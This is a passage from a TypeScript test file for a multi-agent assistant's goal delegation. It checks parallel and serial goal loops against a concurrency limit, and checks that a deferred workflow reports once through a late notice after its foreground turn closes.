      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...parallelPlan, owner_request: ownerSaid } }] }, 0);
  }
  goalInFlight += 1;
  goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
  overlapArrived += 1;
  if (overlapArrived >= 2) {
    releaseOverlap?.();
  }
  await Promise.race([
    new Promise<void>((resolve) => {
      const previous = releaseOverlap;
      releaseOverlap = () => {
        previous?.();
        resolve();
      };
      if (overlapArrived >= 2) {
        resolve();
      }
    }),
    sleep(800),
  ]);
  goalInFlight -= 1;
  return priced({ text: `${agentOf(params)} done.` });
});
const overlapped = await ask("Have the agents look those two up side by side.");
assert(goalMaxInFlight >= 2, `two goal loops ran at the same time (${goalMaxInFlight})`);
assert(overlapped.reply.includes("knowledge done") && overlapped.reply.includes("sales done"), "both side-by-side goals reported back");
passed.push("two goal loops run at the same time, up to the concurrency limit");

mode = "serial";
goalInFlight = 0;
goalMaxInFlight = 0;
setGoalLimitsForTests({ ...limits, maxConcurrent: 1 });
setCompleteForTests(async (params) => {
  modelCalls.push(params);
  if (!isGoal(params)) {
    const last = params.messages.at(-1);
    if (last?.role === "tool") {
      // Aadi reports the workflow in words: a raw JSON reply is stopped by the raw-text guard.
      return priced({ text: inWords(last.content) }, 0);
    }
    return priced({ tools: [{ name: "delegate_tasks", input: { ...parallelPlan, owner_request: ownerSaid } }] }, 0);
  }
  goalInFlight += 1;
  goalMaxInFlight = Math.max(goalMaxInFlight, goalInFlight);
  await sleep(40);
  goalInFlight -= 1;
  return priced({ text: `${agentOf(params)} done.` });
});
await ask("Have the agents look those two up, but only one loop at a time.");
assert(goalMaxInFlight === 1, `the concurrency limit held the second loop (${goalMaxInFlight})`);
passed.push("the concurrency limit holds a second goal loop until the first finishes");

// Shorten the production 45s wait. Hold a real model-loop call until after
// the enclosing Telegram-style scope closes, then check its dependent step and report.
async function testDeferredWorkflow(): Promise<void> {
  setGoalLimitsForTests({ enabled: true, maxConcurrent: 1 });
  const oldWait = process.env.WORKFLOW_WAIT_MS;
  process.env.WORKFLOW_WAIT_MS = "20";
  const turn = new ExecutionBudget(2_000);
  const notices: string[] = [];
  let finishLookup!: () => void;
  const hold = new Promise<void>(resolve => { finishLookup = resolve; });
  setLateNotifier(async text => {
    checkExecution();
    assert(!externalWritesOpen(), "a completion notice cannot start a domain write");
    notices.push(text);
  });
  setCompleteForTests(async params => {
    if (!isGoal(params)) {
      const last = params.messages.at(-1);
      return last?.role === "tool"
        ? priced({ text: last.content }, 0)
        : priced({ tools: [{ name: "delegate_tasks", input: { ...PLAN, owner_request: ownerSaid } }] }, 0);
    }
    if (agentOf(params) === "knowledge") {
      await hold;
      checkExecution();
      return priced({ text: RESEARCH });
    }
    assert(lastText(params).includes(RESEARCH), "the deferred dependent receives the durable lookup result");
    return priced({ text: ACCOUNT });
  });
  try {
    const foreground = await turn.run(() => ask(
      "Have the agents decide whether the latest A2A release is a breaking change and whether an account named Northwind is worth a conversation.",
    ));
    assert(foreground.reply.includes("still running") && notices.length === 0, "the foreground only announces pending work");
    turn.close();
    assert(!turn.run(externalWritesOpen), "the old Telegram continuation has lost admission");
    assert(activeJobWork().length > 0, "shutdown can see the deferred workflow and its pending notice");
    finishLookup();
    await Promise.all(activeJobWork());
    assert(notices.length === 1 && notices[0]!.includes(RESEARCH) && notices[0]!.includes(ACCOUNT),
      "a single late notice reports both completed steps after the parent closes");
    assert(notices[0]!.startsWith(`That job finished: ${PLAN.title}\n`), `it names the job by its title: ${notices[0]}`);
    passed.push("foreground wait ends, dependent workflow finishes under its own budget and reports once");
  } finally {
    turn.close();
    finishLookup();
    setLateNotifier(undefined);
    if (oldWait === undefined) delete process.env.WORKFLOW_WAIT_MS;
    else process.env.WORKFLOW_WAIT_MS = oldWait;
  }
}
await testDeferredWorkflow();

setCompleteForTests(undefined);
resetAgentModelSettings();
setToolInterceptorForTests(undefined);
setGoalLimitsForTests(undefined);
console.log(passed.map((line) => `  ok  ${line}`).join("\n"));
console.log("Goal delegation checks passed.");
process.exit(0);
